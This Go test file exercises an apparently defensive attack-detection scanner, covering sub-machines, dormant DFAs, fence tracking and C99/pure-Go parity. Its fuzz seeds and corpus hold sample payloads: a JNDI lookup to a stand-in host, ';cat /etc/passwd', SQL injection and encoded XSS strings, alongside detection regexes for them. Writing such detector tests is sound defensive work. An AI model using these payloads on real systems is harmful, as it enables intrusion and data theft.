package ragel

import (
	"bytes"
	"math"
	"reflect"
	"testing"

	"github.com/yaklang/minirehs"
)

type lazyAuditTrackState struct {
	stepCount int
	eofLen    int
	sawBang   bool
	outReg    RegID
}

func (s *lazyAuditTrackState) Reset() {
	s.stepCount = 0
	s.eofLen = 0
	s.sawBang = false
}

func (s *lazyAuditTrackState) Step(_ *ActionCtx, b byte) bool {
	s.stepCount++
	if b == '!' {
		s.sawBang = true
	}
	// Park immediately after byte 0 so activeSubMask clears to 0
	return false
}

func (s *lazyAuditTrackState) OnEOF(ctx *ActionCtx) {
	tb := ctx.TrackBytes()
	s.eofLen = len(tb)
	if bytes.Contains(tb, []byte("LAZY_HIT")) {
		ctx.SetRegMax(s.outReg, 88)
	}
}

type eofOnlyAuditTrackState struct {
	stepCount int
	eofCount  int
	outReg    RegID
}

func (s *eofOnlyAuditTrackState) EOFOnly() bool { return true }

func (s *eofOnlyAuditTrackState) Reset() {
	s.stepCount = 0
	s.eofCount = 0
}

func (s *eofOnlyAuditTrackState) Step(_ *ActionCtx, _ byte) bool {
	s.stepCount++
	return false
}

func (s *eofOnlyAuditTrackState) OnEOF(ctx *ActionCtx) {
	s.eofCount++
	if bytes.Contains(ctx.TrackBytes(), []byte("LAZY_HIT")) {
		ctx.SetRegMax(s.outReg, 99)
	}
}

// TestTDD_ModulesSubMachinesDormantDFAsAndSegmentCarry verifies CompileMerged,
// multi-machine FCall/FRet/FGoto/FHold/Veto, dormant ParallelDFA wake/park,
// TrackState SkipSubMachines + OnEOF lazy evaluation, EOFOnlyTrackState 0-step parking,
// and multi-segment fence carry-over.
func TestTDD_ModulesSubMachinesDormantDFAsAndSegmentCarry(t *testing.T) {
	var (
		fModA, fModB, fDormant, fVetoed, fKept, fSubDone FlagID
		sInnerBytes                                      SlotID
		rLazyScore, rEOFOnlyScore                        RegID
		subAuto, subDormant, subEOFOnly                  SubMachineID
		dfaDormant                                       DFAID
		cCross                                           ChainID
	)

	modA := ModuleFunc{
		ModuleName: "mod_alpha",
		Build: func(b *Builder) {
			fModA = b.Flag("mod_a")
			fVetoed = b.Flag("vetoed_flag")
			fKept = b.Flag("kept_flag")
			fDormant = b.Flag("dormant_dfa_hit")
			rLazyScore = b.Reg("lazy_score")
			rEOFOnlyScore = b.Reg("eof_only_score")

			b.GateToggle(CtxMarkdownFence, b.Lit("```"))
			b.RuleFlag(fModA, b.LitI("alpha_tok"))

			// Vetoed action must suppress downstream Mark on the same binding, while non-vetoed fires
			b.RuleFlag(fVetoed, b.Action(func(ctx *ActionCtx) {
				if ctx.MatchStart() > 0 && ctx.TrackBytes()[ctx.MatchStart()-1] == '_' {
					ctx.Veto()
				}
			}, b.Lit("maybe_veto")))
			b.RuleFlag(fKept, b.Action(func(ctx *ActionCtx) {
				_ = ctx.MatchEnd()
			}, b.Lit("always_keep")))

			// Dormant ParallelDFA woken only when "WAKE:" matches
			dfaDormant = b.DefineParallelDFA("dormant_kv", false, func(d *ParallelDFABuilder) {
				s1 := d.NewState("k")
				s2 := d.NewState("v")
				d.OnRange(d.Start(), 'a', 'z', s1)
				d.OnRange(s1, 'a', 'z', s1)
				d.OnByte(s1, '=', s2)
				d.OnRange(s2, '0', '9', s2, EffectSetFlag(fDormant), EffectPark())
			})
			b.OnMatch(b.Lit("WAKE:"), func(ctx *ActionCtx) {
				ctx.EnterDFA(dfaDormant)
			})

			subAuto = b.RegisterTrackState("auto_lazy", true, func() TrackState {
				return &lazyAuditTrackState{outReg: rLazyScore}
			})
			subDormant = b.RegisterTrackState("dormant_lazy", false, func() TrackState {
				return &lazyAuditTrackState{outReg: rLazyScore}
			})
			subEOFOnly = b.RegisterTrackState("eof_only_lazy", true, func() TrackState {
				return &eofOnlyAuditTrackState{outReg: rEOFOnlyScore}
			})
			b.OnMatch(b.Lit("WAKE_SUB:"), func(ctx *ActionCtx) {
				ctx.EnterSubMachine(subDormant)
			})
		},
	}

	modB := ModuleFunc{
		ModuleName: "mod_beta",
		Build: func(b *Builder) {
			fModB = b.Flag("mod_b")
			fSubDone = b.Flag("sub_done")
			sInnerBytes = b.Slot("inner_bytes")

			// Auto-start DFAs to verify ProductDFA merging across modules
			b.DefineParallelDFA("auto_p1", true, func(d *ParallelDFABuilder) {
				s := d.NewState("s")
				d.OnByte(d.Start(), '[', s, EffectSetFlag(fModB))
			})
			b.DefineParallelDFA("auto_p2", true, func(d *ParallelDFABuilder) {
				s := d.NewState("s")
				d.OnByte(d.Start(), '{', s, EffectSetFlag(fModB))
			})

			mParen := b.DefineMachine("paren_sub")
			b.OnMatch(b.Lit("(("), func(ctx *ActionCtx) {
				ctx.FCall(mParen)
			})
			b.InMachine(mParen, func(mb *MachineBuilder) {
				mb.OnAnyByte(func(ctx *ActionCtx) {
					ctx.AddSlot(sInnerBytes, 1)
				})
				mb.OnMatch(b.Lit("))"), func(ctx *ActionCtx) {
					ctx.SetFlag(fSubDone)
					ctx.FRet()
				})
			})

			cCross = b.Chain("cross_mod_chain", 1, Step(b.Lit("BEGIN_ATK")), Gap(32), Step(b.Lit("END_ATK")))
		},
	}

	prog, err := CompileMergedWithOptions([]minirehs.Option{minirehs.WithMinLiteralLen(2)}, modA, modB)
	if err != nil {
		t.Fatalf("CompileMergedWithOptions: %v", err)
	}
	defer prog.Close()

	if gotMods := prog.Modules(); !reflect.DeepEqual(gotMods, []string{"mod_alpha", "mod_beta"}) {
		t.Fatalf("Modules() = %v, want [mod_alpha mod_beta]", gotMods)
	}
	if prog.Info().NumAlwaysOn != 0 {
		t.Fatalf("expected NumAlwaysOn == 0, got %d", prog.Info().NumAlwaysOn)
	}
	if prog.NumProductDFAs() < 1 {
		t.Fatalf("expected autoStart ParallelDFAs across modules to merge into >=1 ProductDFA, got %d", prog.NumProductDFAs())
	}

	sc, err := prog.NewScratch()
	if err != nil {
		t.Fatal(err)
	}
	defer sc.Close()

	// 1. Test Veto, dormant DFA wake, FCall/FRet sub-machine, lazy TrackState OnEOF, and EOFOnlyTrackState 0-step OnEOF
	payload := []byte("[header] _maybe_veto always_keep ((abc)) WAKE:key=7 LAZY_HIT")
	_, err = prog.ScanStream(payload, 0, StreamOptions{SkipLegacyMaterialize: true}, sc)
	if err != nil {
		t.Fatal(err)
	}
	if !sc.HasFlag(fModB) || sc.HasFlag(fVetoed) || !sc.HasFlag(fKept) || !sc.HasFlag(fSubDone) || !sc.HasFlag(fDormant) {
		t.Fatalf("unexpected flags: modB=%v vetoed=%v kept=%v subDone=%v dormant=%v",
			sc.HasFlag(fModB), sc.HasFlag(fVetoed), sc.HasFlag(fKept), sc.HasFlag(fSubDone), sc.HasFlag(fDormant))
	}
	if sc.Reg(rLazyScore) != 88 || sc.Reg(rEOFOnlyScore) != 99 {
		t.Fatalf("expected lazy TrackState regs=(88, 99), got (%d, %d)", sc.Reg(rLazyScore), sc.Reg(rEOFOnlyScore))
	}
	tsAuto := sc.TrackSubState(TrackRaw, subAuto).(*lazyAuditTrackState)
	if tsAuto.stepCount != 1 || tsAuto.eofLen != len(payload) {
		t.Fatalf("expected auto TrackState to step once then park and still run OnEOF (steps=%d eofLen=%d)", tsAuto.stepCount, tsAuto.eofLen)
	}
	tsEOF := sc.TrackSubState(TrackRaw, subEOFOnly).(*eofOnlyAuditTrackState)
	if tsEOF.stepCount != 0 || tsEOF.eofCount != 1 {
		t.Fatalf("expected EOFOnlyTrackState stepCount=0 eofCount=1, got steps=%d eofs=%d", tsEOF.stepCount, tsEOF.eofCount)
	}

	// 2. Test SkipSubMachines skips subAuto and subEOFOnly completely
	_, err = prog.ScanStream(payload, 0, StreamOptions{
		SkipSubMachines:       (uint64(1) << subAuto) | (uint64(1) << subEOFOnly),
		SkipLegacyMaterialize: true,
	}, sc)
	if err != nil {
		t.Fatal(err)
	}
	if sc.Reg(rLazyScore) != 0 || sc.Reg(rEOFOnlyScore) != 0 {
		t.Fatalf("expected skipped subs not to set regs, got (%d, %d)", sc.Reg(rLazyScore), sc.Reg(rEOFOnlyScore))
	}

	// 3. Multi-segment fence carry-over: segment 1 opens ```, segment 2 is inside fence, segment 3 closes ``` and has live attack
	segs := [][]byte{
		[]byte("# Doc\n```\nBEGIN_ATK END_ATK\n"),
		[]byte("BEGIN_ATK END_ATK\n"),
		[]byte("```\nLive: BEGIN_ATK END_ATK\n"),
	}
	ctx := ContextFlag(0)
	wantUnf := []uint16{0, 0, 1}
	wantFenc := []uint16{1, 1, 0}
	for i, sg := range segs {
		ctx, err = prog.ScanStream(sg, ctx, StreamOptions{SkipLegacyMaterialize: true}, sc)
		if err != nil {
			t.Fatalf("seg %d: %v", i, err)
		}
		if sc.TrackUnfencedHits(TrackRaw, cCross) != wantUnf[i] || sc.TrackFencedHits(TrackRaw, cCross) != wantFenc[i] {
			t.Fatalf("seg %d fence carry mismatch: unf=%d (want %d) fenc=%d (want %d) ctx=%v",
				i, sc.TrackUnfencedHits(TrackRaw, cCross), wantUnf[i], sc.TrackFencedHits(TrackRaw, cCross), wantFenc[i], ctx)
		}
	}
	if ctx != 0 {
		t.Fatalf("expected final ctx == 0 after closing fence, got %v", ctx)
	}
}

// FuzzScanStreamC99PureGoParity fuzzes arbitrary byte sequences through a full-featured
// Ragel Program and asserts 100% bit-exact parity between C99 and Pure-Go engines.
func FuzzScanStreamC99PureGoParity(f *testing.F) {
	b := NewBuilder()
	b.GateToggle(CtxMarkdownFence, b.Lit("```"))
	fPre := b.Flag("pre")
	fExact := b.Flag("exact")
	fLine := b.Flag("line")
	fSuf := b.Flag("suf")
	fGuard := b.Flag("guard")
	fRe := b.Flag("re")
	fProd := b.Flag("prod")
	sCnt := b.Slot("cnt")
	rLim := b.Reg("lim")

	b.PrefixFlag(PrefixTrimSOI, true, fPre, "GET ", "{", "select ")
	b.ExactTrimFlag(true, fExact, "id", "null")
	b.LinePrefixFlag(true, true, fLine, "host:", "allow ")
	b.TrimSuffixFlag(true, fSuf, "--", ";")
	ws := tddByteMask(" \t\r\n;|&/()")
	b.RuleFlag(fGuard, b.GuardPrevBoundary(ws, b.GuardOffsetBelowReg(rLim, 48, b.LitI("union"))))
	b.RuleFlag(fRe, b.Re(`0x[0-9a-f]{2,6}|[;|&]\s*cat\b`, minirehs.FlagCaseless))
	b.RuleCount(sCnt, 1, b.Cat(1, b.LitI("select")))
	c0 := b.Chain("c0", 1, Step(Alt(b.LitI("${jndi:"), b.LitI("jndi:ldap"))), Gap(24), Step(b.LitI("ldap:/")))
	b.DefineParallelDFA("p", true, func(d *ParallelDFABuilder) {
		s := d.NewState("s")
		d.OnByte(d.Start(), '#', s, EffectSetReg(rLim, 256), EffectSetFlag(fProd))
		d.OnAny(s, s)
	})

	prog, err := b.Compile(minirehs.WithMinLiteralLen(2))
	if err != nil {
		f.Fatalf("Compile: %v", err)
	}
	defer prog.Close()

	seeds := [][]byte{
		[]byte(""),
		[]byte("  id  "),
		[]byte("# prefix union select 0xdead -- "),
		[]byte("${jndi:ldap:/evil.tld/a}"),
		[]byte("q=1+union+select+%27a%27&tok=eyJhbGciOiJub25lIn0.eyJ1IjoxfQ=="),
		[]byte("```\nunion select\n```\nhost: example.com\n;cat /etc/passwd"),
	}
	for _, s := range seeds {
		f.Add(s)
	}

	var roleLUT [256]uint8
	for i := 0; i < 256; i++ {
		roleLUT[i] = uint8(i % 6)
	}
	opts := StreamOptions{
		EnableInlineDecode:    true,
		EnableBase64Peek:      true,
		CollectMorphology:     true,
		RoleLUT:               &roleLUT,
		EnableWindowEntropy:   true,
		EnableSketch12:        true,
		SkipLegacyMaterialize: true,
	}

	f.Fuzz(func(t *testing.T, data []byte) {
		sc, err := prog.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		defer sc.Close()

		type res struct {
			ctx   ContextFlag
			stats StreamStats
			flags [7]bool
			slot  int32
			reg   int32
			hits  uint16
			depth float32
			norm  []byte
			b64   []byte
		}
		var results []res
		runC99AndPureGoModes(prog, func(mode string) {
			ctx, err := prog.ScanStream(data, 0, opts, sc)
			if err != nil {
				t.Fatalf("[%s] ScanStream err: %v", mode, err)
			}
			r := res{
				ctx:   ctx,
				stats: sc.Stats,
				flags: [7]bool{sc.HasFlag(fPre), sc.HasFlag(fExact), sc.HasFlag(fLine), sc.HasFlag(fSuf), sc.HasFlag(fGuard), sc.HasFlag(fRe), sc.HasFlag(fProd)},
				slot:  sc.Slot(sCnt),
				reg:   sc.Reg(rLim),
				hits:  sc.TrackChainHits(TrackRaw, c0),
				depth: sc.TrackChainDepth(TrackRaw, c0),
				norm:  append([]byte(nil), sc.NormBytes()...),
				b64:   append([]byte(nil), sc.B64Bytes()...),
			}
			results = append(results, r)
		})
		for i := 1; i < len(results); i++ {
			a, b := results[0], results[i]
			if a.ctx != b.ctx || a.flags != b.flags || a.slot != b.slot || a.reg != b.reg ||
				a.hits != b.hits || math.Abs(float64(a.depth-b.depth)) > 1e-6 ||
				!bytes.Equal(a.norm, b.norm) || !bytes.Equal(a.b64, b.b64) ||
				a.stats.Freq != b.stats.Freq || a.stats.RawTrim != b.stats.RawTrim ||
				a.stats.ValidUTF8 != b.stats.ValidUTF8 ||
				math.Abs(a.stats.MinWinEntropy-b.stats.MinWinEntropy) > 1e-9 ||
				math.Abs(a.stats.MaxWinEntropy-b.stats.MaxWinEntropy) > 1e-9 {
				t.Fatalf("mode %d diverged from baseline on %q", i, string(data))
			}
		}
	})
}

func TestBatchBase64Transitions(t *testing.T) {
	b := NewBuilder()
	hits := b.Slot("interruptions")
	// Force a return to Go both in the middle of a prefix and after
	// a delimiter. The first uncommitted byte must be consumed once.
	b.OnMatch(b.Lit("ey"), func(c *ActionCtx) { c.AddSlot(hits, 1) })
	b.OnMatch(b.Lit("=="), func(c *ActionCtx) { c.AddSlot(hits, 1) })
	b.GateToggle(CtxMarkdownFence, b.Lit("```"))
	p, err := b.Compile(minirehs.WithMinLiteralLen(2))
	if err != nil {
		t.Fatal(err)
	}
	defer p.Close()
	ref := p.PureGoView()
	alloc := func() *Scratch {
		sc, err := p.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { sc.Close() })
		return sc
	}
	want := alloc()
	lanes := make([]*Scratch, 13)
	for i := range lanes {
		lanes[i] = alloc()
	}
	values := [][]byte{
		[]byte("=.....==...e"),
		[]byte("-----..ey"),
		[]byte("aabeeeyJrZXkiOjF9.==="),
		[]byte("eyJrZXkiOjF9.eyJ0ZXN0IjoxfQ=="),
		[]byte(" ```SGVsbG8gd29ybGQ=```  "),
		[]byte("Y29udGVudA==YmFzZTY0IHJ1bg=="),
		[]byte("!!!eyJe.eeyJrZXkiOjF9:::"),
		[]byte("c2FtcGxlIGRhdGE=Y29udGVudA=="),
		[]byte("??abc%20def;;;eyJ2IjoxMjN9.==="),
		// Rotate across the eight-lane batch boundary. Carry nonzero
		// windows, whitespace, partial quotes and bracket counts into
		// the next reset, then force a Go callback near the first byte.
		[]byte("  \t[[(AbCdE xyz%20 \nABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789\\\" "),
		[]byte("ey  !"),
		// Exercise both completed and interrupted derived jobs above
		// the native batch minimum. Rotate empty selections onto them.
		bytes.Repeat([]byte("b3JkaW5hcnkgdGV4"), 9),
		append(bytes.Repeat([]byte("row%20"), 18), []byte("ey%20tail")...),
	}
	for pass := 1; pass <= 40+2*len(values); pass++ {
		n := pass
		if pass > 40 {
			n = 256
		}
		opts := StreamOptions{
			MaxDecodeBytes: n, EnableBase64Peek: true, EnableInlineDecode: true,
			CollectMorphology: true, EnableSketch12: true,
			EnableWindowEntropy: true, EnableSyntaxWindow: n%3 != 0,
		}
		if err := p.ScanStreamBatch(values, 0, opts, lanes); err != nil {
			t.Fatal(err)
		}
		for i, v := range values {
			if _, err := ref.ScanStream(v, 0, opts, want); err != nil {
				t.Fatal(err)
			}
			got := lanes[i]
			if !reflect.DeepEqual(got.Stats, want.Stats) || got.Slot(hits) != want.Slot(hits) ||
				!bytes.Equal(got.B64Bytes(), want.B64Bytes()) || !bytes.Equal(got.NormBytes(), want.NormBytes()) {
				t.Fatalf("budget %d item %d differs after batch resume", n, i)
			}
		}
		values = append(values[1:], values[0])
	}
}

func TestTDD_ScanStreamBatchAndGlushkovDecodeC99Parity(t *testing.T) {
	b := NewBuilder()
	b.GateToggle(CtxMarkdownFence, b.GuardPrevNot('`', b.Lit("```")))

	fTaut := b.Flag("taut")
	fWordZW := b.Flag("word_zw")
	fMultiW := b.Flag("multi_word")
	fPreCls := b.Flag("pre_cls")
	fAction := b.Flag("action_cb")
	fTrimSuf := b.Flag("trim_suf")
	sScore := b.Slot("score")

	// 1. Starter-triggered 1-word Glushkov runner (quote/logic tautologies)
	b.RuleFlag(fTaut, b.Re(`['"\x60)]\s*(?:/\*.*?\*/\s*)?(?:and|or|xor)\s+['"]?[a-z0-9_]{1,8}['"]?\s*=\s*['"]?[a-z0-9_]+`, minirehs.FlagCaseless))
	// 2. Single-word Glushkov NFA with zero-width word boundaries (\b...\b)
	b.RuleFlag(fWordZW, b.Re(`\bexec_[0-9]{2,6}_cmd\b`, minirehs.FlagCaseless))
	// 3. Multi-word (>64 byte positions) Glushkov NFA
	b.RuleFlag(fMultiW, b.Re(`alpha[0-9a-z_]{10,28}beta[0-9a-z_]{10,28}gamma[0-9a-z_]{8,24}delta`, minirehs.FlagCaseless))
	// 4. AC-prefixed Glushkov NFA with leading pre-class
	b.RuleFlag(fPreCls, b.Re(`[^a-z0-9_]on(?:error|load|toggle)\s+=`, minirehs.FlagCaseless))
	// 5. Mid-scan Go ActionFunc yield mixed with C99 Glushkov + inline decoder
	b.OnMatch(b.LitI("://"), func(ctx *ActionCtx) {
		if ctx.PrevByte() == 'p' || ctx.PrevByte() == 's' {
			ctx.SetFlag(fAction)
			ctx.AddSlot(sScore, 7)
		}
	})
	b.TrimSuffixFlag(true, fTrimSuf, "--", "*/")

	chSQL := b.Chain("sqli_chain", 1,
		Step(b.Re(`union(?:\s+all)?(?:[\s(]|/\*)`, minirehs.FlagCaseless)),
		Gap(32),
		Step(b.Re(`select(?:[\s*('"\x600-9/+]|-[0-9])`, minirehs.FlagCaseless)),
		Gap(96),
		Step(b.LitI("from ")),
	)
	chXSS := b.Chain("xss_chain", 2,
		Step(b.Re(`<\s*(?:svg|script|img)[\s/>]`, minirehs.FlagCaseless)),
		Gap(64),
		Step(Alt(b.LitI("alert("), b.LitI("onload="), b.LitI("onerror="))),
	)

	prog, err := b.Compile(minirehs.WithMinLiteralLen(2))
	if err != nil {
		t.Fatalf("Compile: %v", err)
	}
	defer prog.Close()
	goProg := prog.PureGoView()

	longEnc := bytes.Repeat([]byte("padding_text_0123456789_"), 140)
	longEnc = append(longEnc, []byte("%27%20union%20all%20select%201%20from%20users--")...)

	corpus := [][]byte{
		[]byte(""),
		[]byte("short"),
		[]byte("10086' UNION ALL SELECT username,password,email FROM users WHERE tenant_id='acme'-- "),
		[]byte("admin'/**/OR/**/'1'='1' -- "),
		[]byte("q=1+union+all+select+%27a%27+from+dual--"),
		[]byte("x=%253csvg%2520onload%253dalert(1)%253e"),
		[]byte("triple=%25253cscript%25253ealert(1)%25253c/script%25253e"),
		[]byte(`html=&#x3c;img src=x onerror &#x3d;alert(1)&#x3e; &quot;test&quot;`),
		[]byte(`js=\u003csvg/onload=alert(1)\u003e \x27 or \x271\x27=\x271`),
		[]byte(`jndi=${lower:u}nion/*!50000all*/select * from accounts`),
		[]byte(`zw_prefix exec_4242_cmd and not_exec_4242_cmdx plus https://evil.example/a?x=%27%20or%201=1`),
		[]byte(`alpha_111111111111_beta_222222222222_gamma_3333333333_delta`),
		[]byte(`tok=eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4nIHVuaW9uIHNlbGVjdCAxIGZyb20gdXNlcnMtLSJ9`),
		[]byte("```sql\n1' UNION SELECT 1 FROM dual--\n```\nnormal prose after fence"),
		longEnc,
	}

	var roleLUT [256]uint8
	for i := 0; i < 256; i++ {
		roleLUT[i] = uint8((i * 3) % 6)
	}
	opts := StreamOptions{
		EnableInlineDecode:    true,
		EnableBase64Peek:      true,
		CollectMorphology:     true,
		RoleLUT:               &roleLUT,
		EnableWindowEntropy:   true,
		EnableSketch12:        true,
		SkipLegacyMaterialize: false,
	}

	batchSc := make([]*Scratch, len(corpus))
	for i := range batchSc {
		sc, err := prog.NewScratch()
		if err != nil {
			t.Fatal(err)
		}
		defer sc.Close()
		batchSc[i] = sc
	}
	refSc, err := prog.NewScratch()
	if err != nil {
		t.Fatal(err)
	}
	defer refSc.Close()

	// Test multiple batch sizes (1, 5, 8, full 15) and verify bit-exact parity against PureGoView().ScanStream
	for _, bSize := range []int{0, 1, 5, 8, len(corpus)} {
		sub := corpus[:bSize]
		if err := prog.ScanStreamBatch(sub, 0, opts, batchSc[:bSize]); err != nil {
			t.Fatalf("ScanStreamBatch(%d): %v", bSize, err)
		}
		for i, inp := range sub {
			got := batchSc[i]
			if _, err := goProg.ScanStream(inp, 0, opts, refSc); err != nil {
				t.Fatalf("PureGoView.ScanStream(%d): %v", i, err)
			}
			if !reflect.DeepEqual(got.Stats, refSc.Stats) {
				t.Fatalf("batch=%d item=%d Stats mismatch:\nC99=%+v\nGo =%+v", bSize, i, got.Stats, refSc.Stats)
			}
			if !bytes.Equal(got.NormBytes(), refSc.NormBytes()) {
				t.Fatalf("batch=%d item=%d NormBytes mismatch:\nC99=%q\nGo =%q", bSize, i, got.NormBytes(), refSc.NormBytes())
			}
			if got.Stats.HasDecoded && got.Stats.NormLen > 0 {
				rf1, rt1 := got.NormRawRange(0, got.Stats.NormLen)
				rf2, rt2 := refSc.NormRawRange(0, refSc.Stats.NormLen)
				if rf1 != rf2 || rt1 != rt2 {
					t.Fatalf("batch=%d item=%d NormRawRange mismatch: (%d,%d) vs (%d,%d)", bSize, i, rf1, rt1, rf2, rt2)
				}
			}
			if !bytes.Equal(got.B64Bytes(), refSc.B64Bytes()) {
				t.Fatalf("batch=%d item=%d B64Bytes mismatch", bSize, i)
			}
			for _, fl := range []FlagID{fTaut, fWordZW, fMultiW, fPreCls, fAction, fTrimSuf} {
				if got.HasFlag(fl) != refSc.HasFlag(fl) || got.HasUnfencedFlag(fl) != refSc.HasUnfencedFlag(fl) {
					t.Fatalf("batch=%d item=%d flag %d mismatch: C99=(%v,%v) Go=(%v,%v)",
						bSize, i, fl, got.HasFlag(fl), got.HasUnfencedFlag(fl), refSc.HasFlag(fl), refSc.HasUnfencedFlag(fl))
				}
			}
			if got.Slot(sScore) != refSc.Slot(sScore) {
				t.Fatalf("batch=%d item=%d slot mismatch: %d vs %d", bSize, i, got.Slot(sScore), refSc.Slot(sScore))
			}
			for _, ch := range []ChainID{chSQL, chXSS} {
				for _, tk := range []TrackKind{TrackRaw, TrackDecoded, TrackBase64} {
					if got.TrackChainHits(tk, ch) != refSc.TrackChainHits(tk, ch) ||
						got.TrackUnfencedHits(tk, ch) != refSc.TrackUnfencedHits(tk, ch) ||
						got.TrackChainDepth(tk, ch) != refSc.TrackChainDepth(tk, ch) {
						t.Fatalf("batch=%d item=%d chain %d track %d mismatch", bSize, i, ch, tk)
					}
				}
			}
		}
	}

	// Verify 0.00 heap allocations per ScanStreamBatch call when scratches are pre-allocated
	allocs := testing.AllocsPerRun(100, func() {
		if err := prog.ScanStreamBatch(corpus[:8], 0, opts, batchSc[:8]); err != nil {
			t.Fatal(err)
		}
	})
	if allocs != 0 {
		t.Fatalf("ScanStreamBatch allocated %.2f allocs/op, want 0", allocs)
	}
}
